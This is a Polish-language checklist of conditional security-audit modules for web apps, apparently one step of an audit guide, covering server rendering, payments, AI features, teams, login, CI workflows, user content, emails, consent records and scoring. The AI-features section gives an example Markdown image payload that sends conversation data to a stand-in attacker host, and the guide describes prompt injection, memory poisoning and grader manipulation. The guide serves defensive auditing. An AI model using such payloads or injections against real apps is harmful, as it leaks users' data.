# Krok 4: moduły dla konkretnych funkcji

Wzorce z `wzorce.md` zależą od budowy apki. Te moduły zależą od tego, co apka robi. **Czytasz tylko moduły, których warunek jest spełniony.** Każdy przeczytany moduł wymieniasz w załączniku z wynikiem, każdy pominięty jednym słowem („nie dotyczy”). Nie przechodzisz modułu „na wszelki wypadek”: czas zabrany logice dostępu z kroku 3 to realna strata.

Spis: [Renderowanie na serwerze](#1-renderowanie-na-serwerze-nextjs-i-podobne) · [Płatności, kredyty i limity](#2-płatności-kredyty-i-limity) · [Funkcje AI](#3-funkcje-ai) · [Organizacje, zespoły i kopie danych](#4-organizacje-zespoły-i-kopie-danych) · [Logowanie i konta](#5-logowanie-i-konta) · [Automatyzacja wydań](#6-automatyzacja-wydań) · [Publiczna treść użytkowników](#7-publiczna-treść-użytkowników) · [Formularze i maile](#8-formularze-i-maile-do-cudzych-adresów) · [Dowody zgód i umów](#9-dowody-zgód-i-umów) · [Wyniki, oceny i certyfikaty](#10-wyniki-oceny-i-certyfikaty)

Zasada dla każdego modułu jest ta sama co wszędzie: znaleziskiem jest ścieżka od żądania do skutku, z miejscem w kodzie. Punkt z listy, którego nie da się doprowadzić do skutku, to utwardzanie albo pozycja do sprawdzenia ręcznie.

## 1. Renderowanie na serwerze (Next.js i podobne)

**Warunek:** apka używa Next.js, Nuxt, SvelteKit, Remix albo innego frameworka, w którym ten sam projekt ma kod serwera i kod przeglądarki.

- **Co serwer wysyła do przeglądarki.** Komponent serwerowy albo funkcja ładująca dane, która przekazuje do komponentu klienta cały rekord z bazy, wysyła wszystkie jego pola w treści strony, także te, których interfejs nie pokazuje (CWE-201). Sprawdź miejsca, w których dane z bazy przechodzą granicę serwer-klient: czy przekazywana jest lista pól, czy cały obiekt. Najgroźniejsze na stronach publicznych, które pokazują dane innych użytkowników.
- **Ochrona tylko w warstwie pośredniej** (`middleware`, hak serwera). Sama warstwa pośrednia to za mało: dopasowanie ścieżek potrafi pominąć trasę (wyrażenie w `matcher`, trasy API, pliki statyczne z danymi), a w Next.js znana dziura CVE-2025-29927 pozwalała ją ominąć jednym nagłówkiem w wersjach sprzed poprawki (audyt bibliotek pokaże, czy wersja jest podatna). Każda trasa, akcja serwera i funkcja pobierająca dane sprawdza logowanie i właściciela sama albo przez wspólną warstwę dostępu do danych (CWE-862).
- **Akcje serwera i funkcje zdalne** są publicznymi adresami. Argumenty przychodzą z przeglądarki i można je podmienić: identyfikator rekordu, identyfikator użytkownika, cena. Akcja wywołana z formularza dostępnego tylko dla administratora jest dostępna dla każdego, kto zna jej identyfikator (CWE-306, CWE-639).
- **Pamięć podręczna serwera wspólna dla użytkowników.** Wynik funkcji zapamiętany bez identyfikatora użytkownika w kluczu (`unstable_cache`, dyrektywa `"use cache"`, pamięć podręczna zapytań, zmienna globalna modułu) trafi do następnej osoby (CWE-524, CWE-488). To samo dotyczy klienta bazy z sesją użytkownika trzymanego w zmiennej globalnej.
- **Zmienne środowiskowe.** Zmienna z publicznym prefiksem trafia do paczki. Zmienna bez prefiksu użyta w komponencie klienta nie zadziała, więc asystent AI „naprawia” to, dodając prefiks do sekretu: sprawdź historię zmian nazw zmiennych (CWE-200).
- **Optymalizacja obrazów i pobieranie adresów:** `images.remotePatterns` z symbolem wieloznacznym w nazwie hosta robi z apki pośrednika do pobierania dowolnych adresów na koszt twórcy (CWE-441, CWE-918).

Fałszywy alarm: dane w treści strony, które i tak są publiczne (nazwa wyświetlana, awatar). Publiczny klucz bazy w paczce.

## 2. Płatności, kredyty i limity

**Warunek:** apka przyjmuje płatności, ma płatne plany, kredyty, punkty, kody rabatowe albo darmowy limit na użytkownika.

- **Sprawdź i zmień w jednym kroku.** Odczyt salda albo limitu i jego zmniejszenie w dwóch osobnych zapytaniach przegrywa z dwoma żądaniami wysłanymi naraz: oba odczytają „1 kredyt”, oba go zużyją (CWE-362, CWE-367). Dotyczy każdego zasobu jednorazowego: kredytu, kodu rabatowego, zaproszenia, miejsca, głosu. Poprawna wersja to jedna instrukcja z warunkiem (`UPDATE ... SET saldo = saldo - 1 WHERE saldo >= 1`), transakcja z blokadą wiersza albo unikalne ograniczenie w bazie.
- **Webhook dostarczony dwa razy albo nie po kolei.** Dostawcy płatności ponawiają zdarzenia i nie gwarantują kolejności. Czy kod zapisuje identyfikator obsłużonego zdarzenia i pomija powtórkę? Drugie dostarczenie „zapłacono” nie może drugi raz dodać kredytów (CWE-837, CWE-294).
- **Zdarzenia, które odbierają dostęp.** Zwrot, spór, nieudane odnowienie, anulowanie subskrypcji: czy cokolwiek je obsługuje. Apka, która tylko nadaje plan, a nigdy go nie odbiera, daje płatny dostęp za jedną opłatę ze zwrotem (CWE-841).
- **Aktywacja po powrocie z płatności.** Plan nadany dlatego, że przeglądarka weszła na stronę „dziękujemy” z identyfikatorem sesji w adresie, bez sprawdzenia na serwerze, że sesja jest opłacona i należy do tego użytkownika (CWE-345, CWE-639).
- **Cena i produkt z klienta.** Identyfikator ceny, kwota, liczba sztuk albo waluta przyjęte z żądania przy tworzeniu płatności. Także wartości ujemne, zero i ułamki tam, gdzie kod zakłada liczbę naturalną (CWE-472, CWE-1284).
- **Koszt jednego zadania.** Limit liczby żądań nie ogranicza kosztu, gdy jedno żądanie może być dowolnie drogie: długi tekst wejściowy, duży plik, wiele ponowień, pętla agenta. Sprawdź limit rozmiaru wejścia, limit długości odpowiedzi modelu i to, czy anulowane albo nieudane zadanie nadal zużywa płatną usługę (CWE-770).
- **Stan płatności w miejscu, które użytkownik sam zmienia:** kolumna planu w profilu edytowalnym z klienta, flaga w danych sesji ustawiana przez przeglądarkę (CWE-269, CWE-915).

Fałszywy spokój: „webhook ma podpis”, więc płatności są czyste. Podpis mówi, kto wysłał zdarzenie, nie ile razy i w jakiej kolejności.

## 3. Funkcje AI

**Warunek:** apka woła model językowy, ma czat, agenta, wyszukiwanie w dokumentach, pamięć rozmów albo serwer MCP.

- **Polecenie systemowe to nie kontrola dostępu.** „Nie pokazuj danych innych użytkowników” w poleceniu dla modelu niczego nie wymusza. Każde narzędzie, które model może wywołać, samo bierze identyfikator użytkownika i zespołu z sesji, nie z argumentów podanych przez model, i samo sprawdza uprawnienia (CWE-862, CWE-441).
- **Uprawnienia narzędzi szersze niż użytkownika.** Narzędzie działające na kluczu administracyjnym albo koncie technicznym zrobi wszystko, o co model poprosi. Zapytaj: co najgorszego może się stać, gdy model posłucha tekstu z dokumentu, strony albo wiadomości innego użytkownika (CWE-1427)? Operacje nieodwracalne (wysyłka, płatność, usunięcie) wymagają potwierdzenia człowieka związanego z konkretną operacją, a nie ogólnej zgody.
- **Wyszukiwanie w dokumentach.** Filtr po właścicielu albo zespole musi być w samym zapytaniu do bazy wektorowej, nie w poleceniu dla modelu i nie po pobraniu wyników. To samo z pamięcią rozmów i pamięcią podręczną odpowiedzi: klucz zawiera użytkownika (CWE-639, CWE-524).
- **Zatrucie pamięci.** Jeśli apka zapisuje „zapamiętane fakty” z rozmów albo dokumentów i używa ich później, jeden użytkownik (albo jeden dokument) może wstrzyknąć polecenie, które zadziała w przyszłych rozmowach, także cudzych, gdy pamięć jest wspólna (CWE-1427).
- **Wyjście modelu na stronie.** Odpowiedź renderowana jako Markdown albo HTML: obrazek z adresem atakującego (`![x](https://atak.example/?d=dane-z-rozmowy)`) wysyła dane z rozmowy przy samym wyświetleniu. Sprawdź, czy renderowanie blokuje obrazy z obcych domen, surowy HTML i odnośniki z protokołem innym niż `https` (CWE-1426, CWE-79).
- **Tajemnice w poleceniu systemowym.** Klucze, kody rabatowe, wewnętrzne reguły cenowe i dane innych klientów wpisane w polecenie dla modelu da się z niego wydobyć rozmową. Polecenie systemowe traktujesz jak treść widoczną dla użytkownika (CWE-200).
- **Koszt:** limit rozmiaru wejścia i załączników przed wysłaniem do modelu, limit długości odpowiedzi, limit kroków pętli agenta, limit na użytkownika w czasie. Funkcja dostępna bez logowania to rachunek wystawiany przez obcych (CWE-770, CWE-306).
- **Serwer MCP wystawiany przez apkę:** kto może się połączyć, czy token ma termin i zakres, czy każde narzędzie sprawdza właściciela zasobu, czy opisy narzędzi nie pochodzą z danych, które użytkownik może zmienić (CWE-613, CWE-285).

Fałszywy alarm: model „mówi coś nie tak”. Znaleziskiem jest dopiero skutek: dane, do których pytający nie ma prawa, wykonana operacja albo koszt.

## 4. Organizacje, zespoły i kopie danych

**Warunek:** apka ma konta firmowe, zespoły, role w ramach grupy, udostępnianie zasobów między użytkownikami albo eksport, wyszukiwarkę i kosz.

- **Czyim administratorem jest pytający.** Kod sprawdza rolę „administrator”, a identyfikator organizacji albo zasobu bierze z żądania: administrator jednej organizacji działa w cudzej (CWE-639, CWE-863). Poprawne sprawdzenie łączy trzy rzeczy: użytkownik z sesji, organizacja zasobu z bazy, rola użytkownika w tej właśnie organizacji.
- **Wszystkie miejsca, w których ten sam rekord wychodzi.** Weź jeden chroniony rekord i prześledź go przez: listę, szczegóły, wyszukiwarkę, eksport, powiadomienie e-mail, podgląd, kanał czasu rzeczywistego, pamięć podręczną, link do pliku. Reguła na głównej tabeli nie chroni kopii w indeksie wyszukiwania ani pliku eksportu (CWE-200, CWE-1220).
- **Po odebraniu dostępu.** Usunięty członek zespołu, cofnięte udostępnienie, obniżona rola: czy stare sesje, tokeny, linki udostępniania, podpisane adresy plików i wpisy w pamięci podręcznej przestają działać (CWE-613)?
- **Eksport i kopia.** Czy eksport zawiera tylko to, co pytający widzi w interfejsie: bez wersji roboczych, usuniętych rekordów, danych innych zespołów, historii zmian (CWE-212).
- **Kosz i przywracanie.** Rekord „usunięty” flagą nadal jest w bazie: czy wszystkie zapytania i reguły dostępu uwzględniają flagę. Przywrócenie rekordu, cofnięcie wersji i import przechodzą przez te same sprawdzenia uprawnień i walidację co zwykły zapis (CWE-841).
- **Zaproszenia:** token zaproszenia jednorazowy, z terminem, związany z konkretnym adresem e-mail i rolą ustaloną przez zapraszającego, nie przez przyjmującego (CWE-640, CWE-269).
- **Wyliczanie:** różnica między „nie istnieje” a „brak dostępu” (inny komunikat, kod, czas odpowiedzi) pozwala sprawdzać, czy dany adres e-mail, nazwa zespołu albo dokument istnieje (CWE-204).

Fałszywy alarm: dane publiczne z założenia (profil publiczny, opublikowana treść) widoczne bez członkostwa.

## 5. Logowanie i konta

**Warunek:** apka ma własną logikę wokół kont: łączenie logowania e-mailem z logowaniem przez dostawcę (Google, GitHub), własny reset hasła, własne linki logowania, własne sesje albo własną obsługę webhooków dostawcy logowania.

- **Łączenie kont po adresie e-mail.** Konto założone hasłem na cudzy adres bez potwierdzenia, a potem logowanie właściciela adresu przez dostawcę, które „dołącza” do tego konta: zakładający zna hasło do konta ofiary. Sprawdź, czy łączenie wymaga potwierdzonego adresu po obu stronach (CWE-287, CWE-620).
- **Link z nagłówka żądania.** Adres w mailu z resetem hasła albo zaproszeniem zbudowany z nagłówka `Host` albo `X-Forwarded-Host` zamiast ze stałej konfiguracji: atakujący wywołuje reset dla ofiary ze swoim nagłówkiem i dostaje jej token, gdy ofiara kliknie (CWE-640, CWE-807).
- **Token od właściwego wystawcy i dla właściwego odbiorcy.** Przy samodzielnej weryfikacji tokenów: sprawdzany jest podpis, wystawca, odbiorca i termin, a algorytm nie jest brany z samego tokenu (CWE-347, CWE-287).
- **Sesje po zmianie.** Zmiana hasła, reset, odebranie roli i wylogowanie unieważniają pozostałe sesje i tokeny odświeżania (CWE-613). Identyfikator sesji zmienia się po zalogowaniu (CWE-384).
- **Odzyskiwanie konta słabsze niż logowanie.** Drugi składnik przy logowaniu, a reset hasła samym mailem bez drugiego składnika. Zmiana adresu e-mail bez potwierdzenia hasłem i bez powiadomienia na stary adres (CWE-640, CWE-620).
- **Webhook dostawcy logowania** (tworzenie i usuwanie użytkowników w tabeli apki): podpis sprawdzany jak przy płatnościach, bo fałszywe zdarzenie tworzy konto albo podmienia dane (CWE-345).
- **Rola i uprawnienia** z danych, których użytkownik nie edytuje. Pola profilu ustawiane przez klienta przy rejestracji nie są źródłem roli (CWE-269).

Fałszywy alarm: logowanie w całości u dostawcy (Supabase Auth, Clerk, Firebase Auth) bez własnego kodu wokół: wtedy sprawdzasz tylko ustawienia w kroku 9 i to, skąd apka bierze rolę.

## 6. Automatyzacja wydań

**Warunek:** repo ma pliki w `.github/workflows/` albo inną automatyzację, która buduje i wdraża apkę z sekretami.

Kto może uruchomić kod w procesie wydania, ten ma sekrety wdrożeniowe i podmienia produkcję. Czytasz każdy plik automatyzacji:

- **Cudzy kod z sekretami.** Wyzwalacz `pull_request_target` (albo `workflow_run`) połączony z pobraniem kodu ze zgłoszonej zmiany: kod obcej osoby działa z sekretami repo (CWE-829).
- **Tekst z zewnątrz w poleceniu.** Wstawienie `${{ github.event.* }}` (tytuł zgłoszenia, nazwa gałęzi, treść komentarza) wprost do bloku `run:`: tytuł zgłoszenia staje się poleceniem powłoki (CWE-78). Bezpieczna wersja przekazuje wartość przez zmienną środowiskową.
- **Uprawnienia tokenu.** Brak bloku `permissions:` albo `write-all`: zadanie do testów dostaje prawo zapisu do repo i wydań (CWE-250).
- **Akcje innych autorów** przypięte do nazwy wersji zamiast do skrótu commita: autor akcji (albo ktoś, kto przejmie jego konto) podmienia kod pod tą samą nazwą (CWE-829, CWE-494). Waga rośnie, gdy zadanie ma sekrety.
- **Sekrety w logach i artefaktach:** wypisywanie zmiennych, plik `.env` zapisany do artefaktu, tryb debugowania (CWE-532).
- **Co trafia na produkcję.** Czy wdrożenie buduje z tej samej wersji, która przeszła testy, i czy zadanie z mniej zaufanego źródła (zgłoszenie z rozwidlenia) może zapisać do pamięci podręcznej albo artefaktu, z którego korzysta zadanie wdrażające (CWE-494).
- **Infrastruktura w repo** (Terraform, konfiguracja zasobników i sieci): zasobniki plików z dostępem publicznym, reguły sieciowe otwarte na cały internet dla portów administracyjnych, sekrety wpisane w pliki (CWE-732, CWE-668, CWE-798).

Gdy zainstalowany jest `zizmor`, uruchom go (`skanery.md`) i potwierdź trafienia w plikach. Fałszywy alarm: repo prywatne jednego autora, bez zgłoszeń z zewnątrz: błędy z dwóch pierwszych punktów nie mają kto wykorzystać, zostaje waga niska i zdanie, że zmieni się to z chwilą otwarcia repo albo dodania współpracowników.

## 7. Publiczna treść użytkowników

**Warunek:** apka pokazuje treść użytkownika osobom spoza jego konta pod domeną twórcy: publiczne notatki, profile, oferty, strony, pliki pod adresem.

Gdy ktoś opublikuje coś szkodliwego (stronę udającą logowanie, cudze dane, nielegalną treść), liczy się, jak szybko twórca to zatrzyma:

- **Zdjęcie jednej rzeczy.** Czy twórca albo moderator może ukryć tę jedną treść (wpis, plik, ofertę) bez usuwania całego konta i bez wdrażania zmiany w kodzie. Szukasz flagi, roli moderatora, trasy administracyjnej. Brak takiej drogi to znalezisko (CWE-841): reakcja na nadużycie trwa wtedy tyle, ile wdrożenie poprawki.
- **Blokada konta.** Czy zablokowanie albo usunięcie konta wyłącza jego publiczne strony i pliki, czy zostają pod tym samym adresem.
- **Blokada przy każdym zapisie.** Wypisz wszystkie drogi, którymi konto coś dodaje albo zmienia (trasy serwera, funkcje bazy, bezpośredni zapis z klienta, zasobnik plików, zgłoszenia, głosy), i przy każdej wskaż linię, która sprawdza blokadę. Blokada tylko przy logowaniu nie działa na sesję, która już trwa; blokada tylko w interfejsie nie działa wcale (CWE-863, CWE-602). Zablokowane konto nadal może usunąć własne treści, wycofać zgodę i pobrać swoje dane: to prawa użytkownika, nie luka.
- **Przerwane przeniesienie pliku.** Ukrycie albo usunięcie często przenosi plik z publicznego zasobnika do prywatnego i osobno zapisuje to w bazie. Gdy jedno się uda, a drugie nie, baza mówi „ukryte”, a plik zostaje publiczny (CWE-460). Sprawdź, czy kod zapisuje stan pośredni przed ruszeniem pliku i czy coś taki stan po czasie wyrównuje.
- **Co zostaje po zdjęciu.** Plik w publicznym zasobniku, kopia w pamięci podręcznej serwera pośredniczącego, podgląd pod starym adresem.
- **Ślad.** Czy po zdjęciu zostaje zapis, kto i kiedy opublikował treść (potrzebny przy zgłoszeniu) i kto podjął decyzję. Czy autor nie skasuje tego śladu, usuwając treść albo konto (kaskada w bazie).
- **Cofnięcie.** Czy zdjętą treść da się przywrócić, gdy decyzja była błędna. Wymagania prawne co do odwołań opisuje `audyt-prawny`.

Wynik wpisujesz do pliku pokrycia i do załącznika także wtedy, gdy droga istnieje („zdejmowanie pojedynczej treści: jest, `plik:linia`”). Fałszywy alarm: treść widoczna tylko dla autora albo jego zespołu.


## 8. Formularze i maile do cudzych adresów

**Warunek:** apka wysyła maila (albo SMS) na adres wpisany w formularzu przez osobę, która nie udowodniła, że to jej adres: zgłoszenie treści, zaproszenie, „wyślij znajomemu”, zapis na listę, kontakt, potwierdzenie zamówienia gościa.

Szkodą jest zasypanie cudzej skrzynki wiadomościami z domeny twórcy. Filtry pocztowe oznaczają wtedy domenę i przestają dochodzić także maile z resetem hasła.

- **Każda droga do wysyłki, nie tylko pierwsza.** Potwierdzenie przyjęcia ma limit, a drugi mail z tego samego formularza (o wyniku, o zniknięciu treści, przypomnienie) już nie, a jego moment wybiera atakujący. Wypisz wszystkie miejsca, które kolejkują wiadomość na adres z formularza, i przy każdym wskaż limit (CWE-799, CWE-770).
- **Od czego liczy się limit.** Limit na ciasteczko albo identyfikator gościa znika po wyczyszczeniu przeglądarki. Limit na adres e-mail omija dopisek po plusie (`ofiara+1@…`, `ofiara+2@…`) i wielkość liter. Potrzebny jest limit na skrzynkę po ujednoliceniu adresu i na adres IP.
- **Treść od obcego w mailu z domeny twórcy.** Pole „imię” albo „wiadomość” trafia do maila do ofiary: ile znaków, czy przejdzie w nim adres strony. To gotowe narzędzie do wyłudzeń (CWE-451).
- **Podrabianie pól.** Zamiana znaków HTML nie wystarcza w wersji tekstowej maila: nowa linia w polu użytkownika wygląda jak następne pole wiadomości („Oświadczenie: tak”, „Decyzja: odrzucono”). Czyta to moderator albo automat, który na tej podstawie decyduje. Pola jednowierszowe są zwijane do jednej linii na wejściu (w schemacie danych), a nie w pojedynczym szablonie (CWE-93).
- **Wyliczanie kont:** odpowiedź formularza nie zdradza, czy adres jest w bazie (CWE-204).

Fałszywy alarm: mail wysyłany wyłącznie na potwierdzony adres zalogowanego konta. Wysyłka na stały adres twórcy, o ile ma limit.

## 9. Dowody zgód i umów

**Warunek:** apka zapisuje akceptację regulaminu, zgody albo oświadczenia. Czy zapis jest prawnie kompletny, ocenia `audyt-prawny`. Tu sprawdzasz, czy da się go podrobić albo zatrzeć.

- **Wersja dokumentu z żądania.** Klient wysyła numer wersji, którą akceptuje, a serwer zapisuje go bez porównania z obowiązującą. Użytkownik zawiera wtedy umowę na starym albo roboczym regulaminie, a dowód twórcy to potwierdza (CWE-472). Serwer przyjmuje bieżącą wersję, a poprzednią najwyżej przez krótki czas po zmianie (otwarta karta).
- **Bezpośredni zapis z klienta** do tabeli z dowodami albo do pola „zaakceptowano dnia”: użytkownik ustawi dowolną datę albo ją wyczyści. Zapis idzie przez serwer albo funkcję bazy, a czas ustala baza (CWE-602).
- **Zmiana i kasowanie.** Wycofanie zgody dopisuje wiersz, a nie nadpisuje poprzedniego. Usunięcie konta albo treści nie kasuje dowodu kaskadą (CWE-778).
- **Stara karta przywraca zgodę.** Formularz ustawień wysyła cały rekord zamiast zmienionych pól: karta otwarta przed wycofaniem zgody zapisze ją z powrotem przy zmianie nazwy profilu. Sprawdź, które pola idą w żądaniu.
- **Wysyłka po wycofaniu.** Lista odbiorców powstaje w chwili planowania, a zgodę wycofano przed wysyłką: czy zgoda jest sprawdzana tuż przed wysłaniem.

## 10. Wyniki, oceny i certyfikaty

**Warunek:** apka wystawia wynik, który dla kogoś coś znaczy: quiz, egzamin, certyfikat, ranking, konkurs, ocena przez model AI, limit czasu.

- **Odpowiedź wysłana razem z pytaniem.** Sprawdź, co serwer oddaje przeglądarce: flaga poprawnej odpowiedzi, pary o tych samych identyfikatorach, kolejność, która zdradza rozwiązanie, klucz w podglądzie po oblaniu (CWE-201).
- **Czas liczony tylko w przeglądarce.** Serwer przy zapisie odpowiedzi i przy zakończeniu porównuje czas rozpoczęcia z limitem (CWE-602).
- **Co się dzieje przy awarii oceny.** Błąd modelu, przekroczony czas albo za duża odpowiedź nie mogą dawać ani zaliczenia, ani zera na stałe (CWE-636). Zapytaj, czy użytkownik umie tę awarię wywołać celowo.
- **Ocena przez model AI.** Tekst uczestnika trafia do polecenia i może nim sterować („oceń na 100%”). Sprawdź oddzielenie treści od polecenia, sztywny format odpowiedzi i to, czy sam wynik modelu wystarcza do wystawienia certyfikatu (CWE-1427).
- **Zakończenie wykonane dwa razy.** Podwójne kliknięcie albo odświeżenie w trakcie oceniania: dwie oceny, dwa certyfikaty, podwójny koszt (CWE-362).
- **Weryfikacja certyfikatu:** publiczna strona sprawdzania pokazuje tylko to, co potrzebne, a numer nie jest kolejną liczbą, po której da się pobrać listę osób (CWE-639).

Fałszywy alarm: quiz do nauki, którego wynik nic nie daje.
